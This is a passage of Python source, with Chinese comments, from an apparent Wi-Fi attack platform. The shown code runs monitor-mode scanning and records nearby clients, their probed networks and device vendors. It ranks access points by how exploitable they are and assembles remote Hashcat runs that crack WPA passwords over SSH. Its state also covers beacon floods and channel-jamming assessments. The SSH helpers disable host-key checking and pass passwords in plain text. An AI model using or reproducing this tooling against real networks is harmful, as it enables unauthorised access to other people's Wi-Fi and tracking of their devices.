                newest = max(cur["scans"], key=lambda s: s.get("at", ""))
                cur["last_rssi"] = newest.get("rssi")
            else:
                cur["best_rssi"] = max(int(cur.get("best_rssi") or -999), int(rec.get("best_rssi") or -999))
                cur["last_rssi"] = cur.get("last_rssi") or rec.get("last_rssi")
            for mac, crec in (rec.get("clients") or {}).items():
                c = cur["clients"].get(mac)
                if not c:
                    cur["clients"][mac] = crec
                else:
                    c["seen"] = max(int(c.get("seen", 0)), int(crec.get("seen", 0)))
                    c["last_seen"] = max(c.get("last_seen", "") or "", crec.get("last_seen", "") or "")
                    cf = [x for x in (c.get("first_seen", ""), crec.get("first_seen", "")) if x]
                    c["first_seen"] = min(cf) if cf else ""
        if not isinstance(lib.get("devices"), dict):
            lib["devices"] = {}
        for mac, drec in (other.get("devices") or {}).items():
            if not isinstance(drec, dict):
                continue
            k = str(drec.get("mac") or mac).strip().lower()
            if not k:
                continue
            cur = lib["devices"].get(k)
            if not cur:
                lib["devices"][k] = drec
            else:
                _merge_device_record(cur, drec)
        lib["version"] = max(int(lib.get("version", 1) or 1), 2)
        lib["updated_at"] = time.strftime("%Y-%m-%d %H:%M:%S")
        save_library(lib)


def _endpoint_candidates(cfg: dict) -> List[tuple]:
    cands: List[tuple] = []
    h = (cfg.get("windows_host") or "").strip()
    p = str(cfg.get("windows_port") or 22)
    if h:
        cands.append((h, p))
    h2 = (cfg.get("windows_host_alt") or "").strip()
    p2 = str(cfg.get("windows_port_alt") or 22)
    if h2 and (h2, p2) not in cands:
        cands.append((h2, p2))
    return cands


def _probe_tcp(host: str, port: str, timeout: float = 2.5) -> bool:
    try:
        s = socket.create_connection((host, int(port)), timeout=timeout)
        s.close()
        return True
    except Exception:
        return False


# 计算节点双通路：主地址（局域网直连）优先，备用地址（公网 DNAT 直连 FTW SSH）兜底。
# 每次调用前做一次轻量 TCP 探测，60 秒内复用结论，避免逐条命令都重探。
_ENDPOINT_CACHE = {"ep": None, "ts": 0.0}


def resolve_endpoint(cfg: dict) -> tuple:
    now = time.time()
    cached = _ENDPOINT_CACHE["ep"]
    if cached and now - _ENDPOINT_CACHE["ts"] < 60:
        return cached
    cands = _endpoint_candidates(cfg)
    chosen = cands[0] if cands else ("", "22")
    for ep in cands:
        if _probe_tcp(*ep):
            chosen = ep
            break
    _ENDPOINT_CACHE["ep"] = chosen
    _ENDPOINT_CACHE["ts"] = now
    return chosen


def ssh_cmd(cfg: dict) -> list:
    """构造 SSH 命令前缀；有密码用 sshpass，无密码免密；自动选可达通路。"""
    base = ["ssh", "-o", "ConnectTimeout=10", "-o", "StrictHostKeyChecking=no", "-o", "BatchMode=yes"]
    pwd = cfg.get("windows_password", "").strip()
    if pwd:
        base = ["sshpass", "-p", pwd] + base
    host, port = resolve_endpoint(cfg)
    return base + ["-p", port, f"{cfg['windows_user']}@{host}"]


def scp_cmd(cfg: dict) -> list:
    """构造 SCP 命令前缀；端口随当前可达通路。"""
    base = ["scp", "-o", "ConnectTimeout=10", "-o", "StrictHostKeyChecking=no", "-o", "BatchMode=yes"]
    pwd = cfg.get("windows_password", "").strip()
    if pwd:
        base = ["sshpass", "-p", pwd] + base
    _host, port = resolve_endpoint(cfg)
    return base + ["-P", port]


# ============================================================
# Windows 节点：字典目录 / 字典预切分 / Hashcat 参数与实时进度
# ============================================================
def _win_norm(p: str) -> str:
    return (p or "").replace("\\", "/")


def _hashcat_parts(cfg: dict):
    hp = _win_norm(cfg.get("hashcat_path", ""))
    if "/" not in hp:
        return "", "hashcat.exe"
    return hp.rsplit("/", 1)[0], hp.rsplit("/", 1)[-1]


def _wordlist_dir(cfg: dict) -> str:
    wd = (cfg.get("wordlist_dir") or "").strip()
    if wd:
        return _win_norm(wd).rstrip("/")
    return _hashcat_parts(cfg)[0].rstrip("/") + "/wordlists"


def _ps_quote(s: str) -> str:
    return "'" + str(s).replace("'", "''") + "'"


def list_wordlists(cfg: dict) -> List[Dict[str, Any]]:
    d = _wordlist_dir(cfg)
    ps = (f"Get-ChildItem -LiteralPath {_ps_quote(d)} -Filter *.txt -ErrorAction SilentlyContinue "
          f"| Sort-Object Name | Select-Object Name,Length | ConvertTo-Json -Compress")
    r = subprocess.run(ssh_cmd(cfg) + [f'powershell -Command "{ps}"'],
                       capture_output=True, text=True, timeout=40)
    data = None
    for line in (r.stdout or "").splitlines():
        line = line.strip()
        if line.startswith("{") or line.startswith("["):
            data = line
    if not data:
        return []
    try:
        j = json.loads(data)
    except Exception:
        return []
    if isinstance(j, dict):
        j = [j]
    out = []
    for it in j:
        try:
            out.append({"name": it.get("Name", ""), "size": int(it.get("Length", 0))})
        except Exception:
            continue
    return [x for x in out if x["name"]]


_CHARSET_REGEX = {
    "digit": r"^[0-9]+$",
    "lower": r"^[a-z]+$",
    "upper": r"^[A-Z]+$",
    "lower_digit": r"^[a-z0-9]+$",
    "upper_lower_digit": r"^[A-Za-z0-9]+$",
    "lower_upper_digit_symbol": r"^[A-Za-z0-9!@#$%^&*()_+\-=\[\]{};:,.<>/?|~`]+$",
    "any": r".*",
}


def filter_wordlist(cfg: dict, name: str, length: int, charset: str) -> Dict[str, Any]:
    """按长度+字符集预切分字典，输出 filtered_<len>_<charset>.txt"""
    d = _wordlist_dir(cfg)
    src = f"{d}/{os.path.basename(name)}"
    out = f"{d}/filtered_{int(length)}_{charset}.txt"
    rx = _CHARSET_REGEX.get(charset, r".*")
    cond = f"$_.Length -eq {int(length)} -and $_ -match {_ps_quote(rx)}"
    if charset == "lower_digit":
        cond += " -and $_ -match '[a-z]' -and $_ -match '[0-9]'"
    ps = (f"Get-Content -LiteralPath {_ps_quote(src)} -ErrorAction Stop "
          f"| Where-Object {{ {cond} }} "
          f"| Set-Content -LiteralPath {_ps_quote(out)} -Encoding utf8; "
          f"@(Get-Content -LiteralPath {_ps_quote(out)} | Measure-Object -Line).Lines")
    r = subprocess.run(ssh_cmd(cfg) + [f'powershell -Command "{ps}"'],
                       capture_output=True, text=True, timeout=180)
    count = None
    for line in reversed((r.stdout or "").strip().splitlines()):
        if line.strip().isdigit():
            count = int(line.strip())
            break
    if r.returncode != 0 and count is None:
        return {"ok": False, "error": ((r.stderr or r.stdout or "").strip()[-300:] or "过滤失败")}
    return {"ok": True, "path": out, "count": count}


def build_hashcat_ps(cfg: dict, hash_rel: str, p: dict) -> str:
    """按攻击模式拼 Hashcat 命令（mask / dict / hybrid6 / hybrid7）"""
    d, exe = _hashcat_parts(cfg)
    mode = (p.get("mode") or "mask").strip()
    hash_mode = str(p.get("hash_mode") or cfg.get("hashcat_mode", "22000"))
    mask = (p.get("mask") or cfg.get("hashcat_mask") or "?d?d?d?d?d?d?d?d").strip()
    charset = (p.get("charset") or "").strip()
    dict_name = (p.get("dictionary") or "").strip()
    dict_path = f"{_wordlist_dir(cfg)}/{dict_name}" if dict_name else ""
    workload = int(p.get("workload") or cfg.get("hashcat_workload", 2) or 2)
    device = int(p.get("device") or cfg.get("hashcat_device", 2) or 2)
    force = p.get("force")
    if force is None:
        force = bool(cfg.get("hashcat_force", True))

    chars = ""
    if charset:
        chars = f" -1 {_ps_quote(charset)}"

    if mode == "dict":
        if not dict_path:
            raise ValueError("未选择字典文件")
        body = f"-a 0 -m {hash_mode} {hash_rel} {_ps_quote(dict_path)}"
    elif mode == "hybrid6":
        if not dict_path:
            raise ValueError("混合模式需要选择字典文件")
        body = f"-a 6 -m {hash_mode} {hash_rel} {_ps_quote(dict_path)} {_ps_quote(mask)}"
    elif mode == "hybrid7":
        if not dict_path:
            raise ValueError("混合模式需要选择字典文件")
        body = f"-a 7 -m {hash_mode} {hash_rel} {_ps_quote(mask)} {_ps_quote(dict_path)}"
    else:
        body = f"-a 3 -m {hash_mode} {hash_rel} {_ps_quote(mask)}{chars}"

    opts = f" -w {workload} -D {device}" + (" --force" if force else "") + " --potfile-disable --status --status-timer 3"
    return f"cd {_ps_quote(d)}; .\\{exe} " + body + opts


def _parse_hashcat_line(line: str):
    st = attack_state
    m = re.search(r"Progress\.*:\s*(\d+)/(\d+)\s*\(([\d.]+)%\)", line)
    if m:
        st["progress"] = {"done": int(m.group(1)), "total": int(m.group(2)),
                          "percent": float(m.group(3))}
    if "Speed" in line and ":" in line:
        st["speed"] = line.split(":", 1)[1].strip()
    if "Recovered" in line and ":" in line:
        st["recovered"] = line.split(":", 1)[1].strip()
    if line.strip().startswith("Status") and ":" in line:
        st["hashcat_status"] = line.split(":", 1)[1].strip()


def run_hashcat_stream(cfg: dict, ps_inner: str, timeout: int = 1800) -> str:
    """SSH 前台跑 Hashcat，逐行读取状态，实时更新 progress/speed"""
    global attack_state
    proc = subprocess.Popen(
        ssh_cmd(cfg) + [f'powershell -Command "{ps_inner.replace(chr(34), chr(92) + chr(34))}"'],
        stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True, bufsize=1,
    )
    lines: List[str] = []
    deadline = time.time() + timeout
    try:
        while True:
            if time.time() > deadline:
                proc.kill()
                lines.append("TIMEOUT")
                break
            r, _, _ = select.select([proc.stdout], [], [], 1.0)
            if r:
                line = proc.stdout.readline()
                if not line:
                    if proc.poll() is not None:
                        break
                    continue
                lines.append(line.rstrip())
                _parse_hashcat_line(line)
            elif proc.poll() is not None:
                break
    finally:
        try:
            proc.wait(timeout=5)
        except Exception:
            proc.kill()
    return "\n".join(lines)


# ============================================================
# 全局状态
# ============================================================
scan_state: Dict[str, Any] = {"status": "idle", "aps": [], "unassociated": [], "started_at": None, "duration": 0}
attack_state: Dict[str, Any] = {"status": "idle", "log": [], "result": None, "target": None}
probe_state: Dict[str, Any] = {"status": "idle", "started_at": None, "finished_at": None,
                                "targets": [], "channels": [], "responses": [],
                                "sent": 0, "error": ""}
lab_state: Dict[str, Any] = {"status": "idle", "started_at": None, "finished_at": None,
                             "target": None, "seconds": 0, "frames": [], "events": [],
                             "summary": {}, "error": ""}
# 同信道压制评估：独立状态，避免和普通实验室任务互相覆盖。
assess_state: Dict[str, Any] = {"status": "idle", "mode": "assess",
                                "phase": "idle", "channel": 0,
                                "target": {}, "seconds": 0,
                                "progress": 0, "elapsed": 0,
                                "baseline": {}, "during": {}, "after": {},
                                "verdict": "", "loss_pct": None, "error": ""}
assess_cancel_event = threading.Event()
assess_proc = None
# Beacon Flood 等长时间任务需要可中断；停止时先置事件，再终止 helper。
lab_cancel_event = threading.Event()
lab_active_proc = None
phy_state: Dict[str, Any] = {"status": "idle", "started_at": None, "finished_at": None,
                             "channel": 36, "frames": 300, "results": [],
                             "current": "", "error": "", "progress_path": ""}
ACTIVE_ATTACK_STATES = {
    "starting", "scanning_clients", "capturing", "converting",
    "uploading", "cracking",
}
state_lock = GPS_STATE_LOCK
scan_stop_flag = False


# OUI 厂商数据库
_oui_db = {}
def load_oui_db():
    global _oui_db
    oui_file = "/usr/share/nmap/nmap-mac-prefixes"
    if not os.path.exists(oui_file):
        return
    try:
        with open(oui_file, "r", encoding="utf-8", errors="ignore") as f:
            for line in f:
                line = line.strip()
                if not line or line.startswith("#"):
                    continue
                parts = line.split(None, 1)
                if len(parts) == 2 and len(parts[0]) == 6:
                    _oui_db[parts[0].upper()] = parts[1]
    except Exception:
        pass

def lookup_mac_vendor(mac: str) -> str:
    if not mac or len(mac) < 8:
        return ""
    oui = mac.replace(":", "").replace("-", "")[:6].upper()
    return _oui_db.get(oui, "")


# OUI 注册名 → 品牌短名；未命中时取注册名首段并去掉公司后缀
_VENDOR_BRAND = [
    (("apple",), "Apple"),
    (("samsung",), "三星"),
    (("xiaomi", "redmi", "beijing xiaomi mobile", "xiaomi communications"), "小米"),
    (("huawei", "huawei device", "huawei technologies", "huawei digital"), "华为"),
    (("honor", "honor device"), "荣耀"),
    (("oppo", "guangdong oppo", "oppo mobile"), "OPPO"),
    (("vivo", "guangdong vivo"), "vivo"),
    (("oneplus", "shanghai oneplus"), "一加"),
    (("realme",), "realme"),
    (("motorola", "lenovo motorola"), "摩托罗拉"),
    (("nokia", "nokia corporation"), "诺基亚"),
    (("sony", "sony interactive"), "索尼"),
    (("intel",), "Intel"),
    (("dell",), "戴尔"),
    (("lenovo", "beijing lenovo"), "联想"),
    (("asus", "asus computer"), "华硕"),
    (("acer", "acer incorporated"), "宏碁"),
    (("msi", "micro-star"), "微星"),
    (("tp-link", "tplink", "tp-link technologies"), "TP-Link"),
    (("netgear",), "网件"),
    (("tenda", "shenzhen tenda"), "腾达"),
    (("mercury", "mercury communication"), "水星"),
    (("d-link", "dlink", "d-link corporation"), "D-Link"),
    (("h3c", "new h3c"), "H3C"),
    (("ruijie", "ruijie networks"), "锐捷"),
    (("ubiquiti", "ubiquiti networks"), "Ubiquiti"),
    (("aruba", "aruba networks"), "Aruba"),
    (("ruckus", "ruckus wireless"), "Ruckus"),
    (("cisco", "cisco systems"), "思科"),
    (("mikrotik", "mikrotikls"), "MikroTik"),
    (("zte", "zte corporation"), "中兴"),
    (("fiberhome", "wuhan fiberhome"), "烽火"),
    (("espressif", "espressif inc"), "乐鑫 ESP"),
    (("bouffalo", "bouffalo lab"), "博流"),
    (("tuya", "tuya smart", "smartlife"), "涂鸦"),
    (("yeelight", "yeelink", "yeelight technology"), "Yeelight"),
    (("midea", "guangdong midea"), "美的"),
    (("gree", "gree electric"), "格力"),
    (("haier", "haier smart"), "海尔"),
    (("hisense", "qingdao hisense"), "海信"),
    (("raspberry pi", "raspberry pi trading"), "树莓派"),
    (("synology",), "群晖"),
    (("qnap", "qnap systems"), "威联通"),
    (("sonos",), "Sonos"),
    (("bose", "bose corporation"), "Bose"),
    (("harman", "harman international", "harman kardon"), "哈曼"),
    (("jbl", "jbl enterprise"), "JBL"),
    (("nintendo", "nintendo co"), "任天堂"),
    (("hikvision", "hangzhou hikvision"), "海康威视"),
    (("dahua", "zhejiang dahua"), "大华"),
    (("ezviz", "hangzhou ezviz software"), "萤石"),
    (("reolink", "shenzhen reolink"), "Reolink"),
    (("brother", "brother industries"), "Brother"),
    (("epson", "seiko epson"), "爱普生"),
    (("canon", "canon inc"), "佳能"),
    (("xerox", "xerox corporation"), "施乐"),
    (("mediatek", "mediatek inc"), "联发科"),
]

_VENDOR_TAIL = re.compile(
    r",?\s*(ltd|llc|co\.?|corporation|corp|inc\.?|technology|technologies|electronics|electronic|"
    r"software|communication|communications|device|devices|international|gmbh|s\.a\.?|pvt\.?|private)\.?\s*$",
    re.I,
)


def vendor_brand(vendor: str) -> str:
    """把 OUI 注册名压成品牌短名；未命中时返回注册名首段（去后缀），空串表示无厂商信息。"""
    v = (vendor or "").lower().strip()
    if not v:
        return ""
    for keys, brand in _VENDOR_BRAND:
        for k in keys:
            if re.search(r"\b" + re.escape(k) + r"\b", v):
                return brand
    name = _VENDOR_TAIL.sub("", v).strip().split(",")[0].strip()
    if not name:
        return ""
    return " ".join(w.capitalize() for w in name.split())

def is_random_mac(mac: str) -> bool:
    try:
        first_byte = int(mac.split(":")[0], 16)
        return (first_byte & 0x02) != 0
    except Exception:
        return False

# 启动时加载 OUI 数据库
load_oui_db()


def log_attack(msg: str):
    with state_lock:
        attack_state["log"].append(f"[{time.strftime('%H:%M:%S')}] {msg}")
        # 保留最近200条
        if len(attack_state["log"]) > 200:
            attack_state["log"] = attack_state["log"][-200:]


# ============================================================
# 扫描引擎
# ============================================================
def channel_to_frequency(channel: str) -> int:
    """信道转中心频率(MHz)。仅覆盖 2.4G/5G（本项目网卡不涉及 6G）。"""
    try:
        ch = int(str(channel).split(";")[0].strip())
    except Exception:
        return 0
    if 1 <= ch <= 13:
        return 2412 + 5 * (ch - 1)
    if ch == 14:
        return 2484
    if 32 <= ch <= 177:
        return 5000 + 5 * ch
    return 0


def build_auth_mode(privacy: str, cipher: str, authentication: str) -> str:
    """拼出 WiGLE 风格的加密描述，例如 [WPA2-PSK-CCMP][ESS]。"""
    p = (privacy or "").strip().upper()
    c = (cipher or "").strip().upper()
    a = (authentication or "").strip().upper()
    if not p and not c and not a:
        return "[OPEN]"
    parts = [x.replace(" ", "-") for x in (p, a, c) if x]
    return "[" + "-".join(parts) + "]"


# ---- 可利用漏洞分层（与离线 exploitable 报告口径一致；互斥，同一 AP 只归一个主层）----
# A0 已破解（攻击后状态，置于最前）；A1 WEP；B1 WPA3 过渡；B2 TKIP；C1 仅无 PMF；D 无标记；X OPEN 另题
AP_TIER_LABELS = {
    "A0_CRACKED": "A0 · 已破解（口令已验证）",
    "A1_WEP": "A1 · WEP 可离线破解",
    "B1_WPA3过渡": "B1 · WPA3 过渡可降级",
    "B2_TKIP": "B2 · TKIP 旧套件",
    "C1_仅无PMF": "C1 · 仅无 PMF",
    "D_无标记": "D · 无已知标记",
    "X_OPEN": "X · OPEN 无加密（另题）",
}


def classify_ap_tier(ap: dict, known_bssids: set) -> str:
    """按离线报告的互斥优先级给单个 AP 分层。口径：OPEN > WEP > WPA3过渡 > TKIP > 仅无PMF > D。"""
    am = (ap.get("auth_mode") or "").upper()
    cipher = (ap.get("cipher") or "")
    privacy = (ap.get("privacy") or "")
    bssid = (ap.get("bssid") or "").lower()
    if bssid in known_bssids:
        return "A0_CRACKED"
    is_open = privacy == "OPN" or "[OPEN]" in am
    is_wep = "WEP" in am or cipher == "WEP"
    tkip = "TKIP" in am or "TKIP" in cipher
    transition = ("SAE" in am and "PSK" in am)
    pmf_off = (ap.get("pmf_required") is False) and "SAE" not in am
    if is_open:
        return "X_OPEN"
    if is_wep:
        return "A1_WEP"
    if transition:
        return "B1_WPA3过渡"
    if tkip:
        return "B2_TKIP"
    if pmf_off:
        return "C1_仅无PMF"
    return "D_无标记"


def parse_csv_line(line: str) -> List[str]:
    """按 CSV 规则解析单行，兼容带逗号/引号的 SSID；失败时退回简单切分。"""
    try:
        return [x.strip() for x in next(csv.reader([line]))]
    except Exception:
        return [x.strip() for x in line.split(",")]


def parse_airodump_csv(csv_file: str):
    """解析 airodump-ng CSV 文件，返回 (aps, stations)"""
    aps = []
    stations = []
    if not os.path.exists(csv_file):
        return aps, stations
    try:
        result = subprocess.run(["sudo", "cat", csv_file], capture_output=True, text=True)
        csv_content = result.stdout
    except Exception:
        return aps, stations
    lines = csv_content.strip().split("\n")
    section = None
    for line in lines:
        if line.startswith("BSSID,"):
            section = "ap"
            continue
        if line.startswith("Station MAC,"):
            section = "station"
            continue
        if not line.strip():
            continue
        parts = parse_csv_line(line)
        if section == "ap" and len(parts) >= 14 and parts[0] and parts[0] != "BSSID":
            bssid = parts[0]
            channel = parts[3] if len(parts) > 3 else ""
            privacy = parts[5] if len(parts) > 5 else ""
            cipher = parts[6] if len(parts) > 6 else ""
            authentication = parts[7] if len(parts) > 7 else ""
            power = parts[8] if len(parts) > 8 else ""
            essid = parts[13] if len(parts) > 13 else ""
            if bssid:
                try:
                    pwr = int(power)
                except Exception:
                    pwr = -99
                def _int_or(v, d=0):
                    try:
                        return int(str(v).strip())
                    except Exception:
                        return d
                # airodump 会给“只见到非 beacon 帧、没测到信号”的条目写 PWR=-1 且 0 个 beacon，
                # 这类占位行不是真实 AP（无 ESSID、channel 可能是 -1），直接丢弃，避免列表出现假条目
                if pwr == -1 and _int_or(parts[9] if len(parts) > 9 else 0) == 0:
                    continue
                aps.append({
                    "bssid": bssid, "essid": essid,
                    "channel": channel, "frequency": channel_to_frequency(channel),
                    "speed": parts[4] if len(parts) > 4 else "",
                    "privacy": privacy, "cipher": cipher, "authentication": authentication,
                    "auth_mode": build_auth_mode(privacy, cipher, authentication),
                    "power": pwr, "rssi": pwr, "best_rssi": pwr, "last_rssi": pwr,
                    "beacons": _int_or(parts[9] if len(parts) > 9 else 0),
                    "ivs": _int_or(parts[10] if len(parts) > 10 else 0),
                    "lan_ip": parts[11] if len(parts) > 11 else "",
                    "id_length": parts[12] if len(parts) > 12 else "",
                    "key": parts[14] if len(parts) > 14 else "",
                    "ap_first_seen": parts[1] if len(parts) > 1 else "",
                    "ap_last_seen": parts[2] if len(parts) > 2 else "",
                    "vendor": lookup_mac_vendor(bssid),
                    "type": "WIFI",
                    "clients": [],
                })
        elif section == "station" and len(parts) >= 6 and parts[0] and parts[0] != "Station MAC":
            sta_mac = parts[0].strip()
            # 本机 airodump 的 Station 段: MAC, First, Last, Power, #Packets, BSSID, Probed ESSIDs
            sta_power = parts[3] if len(parts) > 3 else ""
            sta_packets = parts[4] if len(parts) > 4 else "0"
            sta_bssid = str(parts[5] if len(parts) > 5 else "").strip()
            sta_first = parts[1] if len(parts) > 1 else ""
            sta_last = parts[2] if len(parts) > 2 else ""
            # Probed ESSIDs 可能是逗号分隔的多个字段，也可能被引号包住
            probed_items = []
            for part in parts[6:]:
                for item in str(part).split(","):
                    item = item.strip()
                    if item and item not in probed_items:
                        probed_items.append(item)
            try:
                sta_pwr = int(sta_power)
            except Exception:
                sta_pwr = -99
            try:
                sta_pkts = int(sta_packets)
            except Exception:
                sta_pkts = 0
            assoc = bool(sta_bssid) and sta_bssid.lower() not in ("(not associated)", "not associated")
            stations.append({
                "mac": sta_mac,
                "power": sta_pwr,
                "packets": sta_pkts,
                "bssid": sta_bssid if assoc else "",
                "association": "associated" if assoc else "none",
                "raw_bssid": sta_bssid,
                "sta_first_seen": sta_first,
                "sta_last_seen": sta_last,
                "probed_essids": probed_items,
                "vendor": lookup_mac_vendor(sta_mac),
                "is_random": is_random_mac(sta_mac),
            })
    return aps, stations


# ---- AP 协议 / PMF 检测（从 airodump 的 pcap 离线解析 Beacon / Probe Response） ----
def _bool_field(v: str):
    v = (v or "").strip().lower()
    if v in ("true", "1", "yes"):
        return True
    if v in ("false", "0", "no"):
        return False
    return None


def _pcap_beacon_ies(pcap_file: str):
    """最小 pcap/radiotap 解析：只取 Beacon/Probe Response 的 IE。

    tshark 4.6.6 没有 wlan.he.capabilities 字段，这里补 HE Capabilities
    （扩展 IE 255 + ext id 35），同时读 RSN 的 MFPR/MFPC 位。
    """
    import struct
    out = {}
    try:
        with open(pcap_file, "rb") as f:
            hdr = f.read(24)
            if len(hdr) < 24:
                return out
            if struct.unpack("<I", hdr[:4])[0] == 0xa1b2c3d4:
                endian = "<"
            elif struct.unpack(">I", hdr[:4])[0] == 0xa1b2c3d4:
                endian = ">"
            else:
                return out
            linktype = struct.unpack(endian + "I", hdr[20:24])[0]
            while True:
                rh = f.read(16)
                if len(rh) < 16:
                    break
                incl_len = struct.unpack(endian + "I", rh[8:12])[0]
                data = f.read(incl_len)
                if len(data) < incl_len:
                    break
                if linktype == 127:
                    if len(data) < 4:
                        continue
                    rlen = struct.unpack("<H", data[2:4])[0]
                    frame = data[rlen:]
                elif linktype == 105:
                    frame = data
                else:
                    continue
                if len(frame) < 36:
                    continue
                fc = struct.unpack("<H", frame[0:2])[0]
                ftype = (fc >> 2) & 3
                subtype = (fc >> 4) & 0xf
                if ftype != 0 or subtype not in (5, 8):
                    continue
                bssid = frame[16:22].hex(":")
                ies = frame[36:]
                i = 0
                ht = vht = erp = he = eht = False
                mfpr = mfpc = False
                while i + 2 <= len(ies):
                    tid = ies[i]
                    ln = ies[i + 1]
                    val = ies[i + 2:i + 2 + ln]
                    i += 2 + ln
                    if tid == 42:
                        erp = True
                    elif tid == 45:
                        ht = True
                    elif tid == 191:
                        vht = True
                    elif tid == 255 and val and val[0] == 35:
                        he = True
                    elif tid == 255 and val and val[0] == 108:
                        eht = True
                    elif tid == 48 and len(val) >= 8:
                        # version(2) + group(4) + pairwise count(2)
                        try:
                            pos = 2 + 4
                            pc = struct.unpack("<H", val[pos:pos + 2])[0]
                            pos += 2 + 4 * pc
                            ac = struct.unpack("<H", val[pos:pos + 2])[0]
                            pos += 2 + 4 * ac
                            caps = struct.unpack("<H", val[pos:pos + 2])[0]
                            mfpc = bool(caps & 0x0040)
                            mfpr = bool(caps & 0x0080)
                        except Exception:
                            pass
                out[bssid] = {"ht": ht, "vht": vht, "erp": erp, "he": he, "eht": eht,
                              "mfpr": mfpr, "mfpc": mfpc}
    except Exception:
        return out
    return out


def enrich_ap_security(aps, pcap_file: str):
    """给 AP 列表补 802.11 协议代际和 PMF 状态。

    tshark 4.6 的字段：
      wlan.rsn.capabilities.mfpr / mfpc  -> PMF required / capable
      wlan.ht.capabilities              -> 802.11n
      wlan.vht.capabilities             -> 802.11ac
      wlan.tag.number=42                -> ERP（2.4G 的 802.11g）
    802.11ax 由 raw IE 的 HE Capabilities（ext id 35）补充判断。
    """
    if not aps or not os.path.exists(pcap_file):
        return
    raw_map = _pcap_beacon_ies(pcap_file)
    try:
        r = subprocess.run(
            ["tshark", "-r", pcap_file, "-Y",
             "wlan.fc.type_subtype == 8 || wlan.fc.type_subtype == 5",
             "-T", "fields",
             "-e", "wlan.bssid",
             "-e", "wlan.ssid",
             "-e", "wlan.rsn.capabilities.mfpr",
             "-e", "wlan.rsn.capabilities.mfpc",
             "-e", "wlan.ht.capabilities",
             "-e", "wlan.vht.capabilities",
             "-e", "wlan.tag.number"],
            capture_output=True, text=True, timeout=20,
        )
        rows = (r.stdout or "").splitlines()
    except Exception:
        rows = []
    by_bssid = {}
    for line in rows:
        cols = line.split("\t")
        if len(cols) < 7:
            continue
        bssid = (cols[0] or "").strip().lower()
        if not bssid:
            continue
        mfpr = _bool_field(cols[2])
        mfpc = _bool_field(cols[3])
        ht = bool((cols[4] or "").strip())
        vht = bool((cols[5] or "").strip())
        tags = set(x.strip() for x in (cols[6] or "").split(",") if x.strip())
        erp = "42" in tags
        # 新 Beacon 覆盖旧值；同一 BSSID 多帧时结果一致
        by_bssid[bssid] = (mfpr, mfpc, ht, vht, erp)
    for bssid, rv in raw_map.items():
        if bssid not in by_bssid:
            by_bssid[bssid] = (rv.get("mfpr"), rv.get("mfpc"), rv.get("ht"),
                               rv.get("vht"), rv.get("erp"))
    if not by_bssid:
        return
    for ap in aps:
        key = (ap.get("bssid") or "").strip().lower()
        if key not in by_bssid:
            continue
        mfpr, mfpc, ht, vht, erp = by_bssid[key]
        raw = raw_map.get(key, {})
        if mfpr is None and "mfpr" in raw:
            mfpr = raw.get("mfpr")
        if mfpc is None and "mfpc" in raw:
            mfpc = raw.get("mfpc")
        ht = bool(ht or raw.get("ht"))
        vht = bool(vht or raw.get("vht"))
        erp = bool(erp or raw.get("erp"))
        he = bool(raw.get("he"))
        eht = bool(raw.get("eht"))
        if mfpr:
            ap["pmf"] = "required"
        elif mfpc:
            ap["pmf"] = "capable"
        elif mfpr is False and mfpc is False:
            ap["pmf"] = "none"
        else:
            ap["pmf"] = "unknown"
        ap["pmf_required"] = bool(mfpr)
        ap["pmf_capable"] = bool(mfpc)
        ap["ht"] = ht
        ap["vht"] = vht
        ap["erp"] = erp
        ap["he"] = he
        ap["eht"] = eht
        ch = str(ap.get("channel") or "")
        try:
            chn = int(ch)
        except Exception:
            chn = 0
        if eht:
            ap["protocol"] = "802.11be"
        elif he:
            ap["protocol"] = "802.11ax"
        elif vht:
            ap["protocol"] = "802.11ac"
        elif ht:
            ap["protocol"] = "802.11n"
        elif 1 <= chn <= 14:
            ap["protocol"] = "802.11g" if erp else "802.11b"
        elif chn >= 32:
            ap["protocol"] = "802.11a"
        else:
            ap["protocol"] = ""


# ---- WPS 检测（对 airodump 同时输出的 pcap 跑 wash 离线解析） ----
_wps_cache: Dict[str, Any] = {}
_wps_busy = False


def _probe_wps_async(pcap_file: str):
    """wash 放到后台线程跑，避免卡住扫描刷新"""
    global _wps_busy
    if _wps_busy:
        return
    _wps_busy = True
    try:
        probe_wps(pcap_file)
    finally:
        _wps_busy = False


def parse_wash_json(text: str) -> Dict[str, Any]:
    out: Dict[str, Any] = {}
    for line in (text or "").splitlines():
        line = line.strip()
        if not line.startswith("{"):
            continue
        try:
            j = json.loads(line)
        except Exception:
            continue
        bssid = str(j.get("bssid") or "").lower()
        if not bssid:
            continue
        ver = j.get("wps_version")
        ver_map = {16: "1.0", 32: "2.0"}   # wash 内部版本枚举
        out[bssid] = {
            "wps": True,   # wash 只输出启用了 WPS 的 AP
            "wps_version": ver_map.get(ver, str(ver) if ver else ""),
            "wps_locked": int(j.get("wps_locked") or 0) == 1,
            "wps_device": str(j.get("wps_device_name") or ""),
        }
    return out


def probe_wps(pcap_file: str, timeout: int = 12) -> Dict[str, Any]:
    """把抓包文件复制一份给 wash 解析，返回累计的 WPS 结果缓存"""
    try:
        # airodump-ng 的 pcap 输出实际存为 .cap，两种后缀都兼容
        cand = [pcap_file]
        if pcap_file.endswith(".pcap"):
            cand.append(pcap_file[:-5] + ".cap")
        src = next((p for p in cand if os.path.exists(p) and os.path.getsize(p) > 512), None)
        if not src:
            return _wps_cache
        tmp = "/tmp/wps_probe.cap"
        subprocess.run(["sudo", "cp", src, tmp], capture_output=True)
        subprocess.run(["sudo", "chmod", "644", tmp], capture_output=True)
        r = subprocess.run(["sudo", "wash", "-f", tmp, "-j"],
                           capture_output=True, text=True, timeout=timeout)
        _wps_cache.update(parse_wash_json(r.stdout))
    except Exception:
        pass
    return _wps_cache


def mon_iface(cfg: dict) -> str:
    """当前配置的 monitor 接口名"""
    return (cfg.get("monitor_interface") or "wlan1mon").strip()


def ensure_monitor(cfg: dict) -> str:
    """确保 monitor 接口存在；缺失时尝试创建，全程不动 NetworkManager / wlan0 上网链路"""
    mon = mon_iface(cfg)
    if os.path.exists(f"/sys/class/net/{mon}"):
        return mon
    base = mon[:-3] if mon.endswith("mon") else mon
    try:
        subprocess.run(["sudo", "nmcli", "device", "set", base, "managed", "no"],
                       capture_output=True, timeout=10)
        subprocess.run(["sudo", "airmon-ng", "start", base],
                       capture_output=True, timeout=45)
        if not os.path.exists(f"/sys/class/net/{mon}"):
            subprocess.run(["sudo", "iw", "dev", base, "interface", "add", mon, "type", "monitor"],
                           capture_output=True, timeout=20)
        subprocess.run(["sudo", "ip", "link", "set", mon, "up"], capture_output=True, timeout=10)
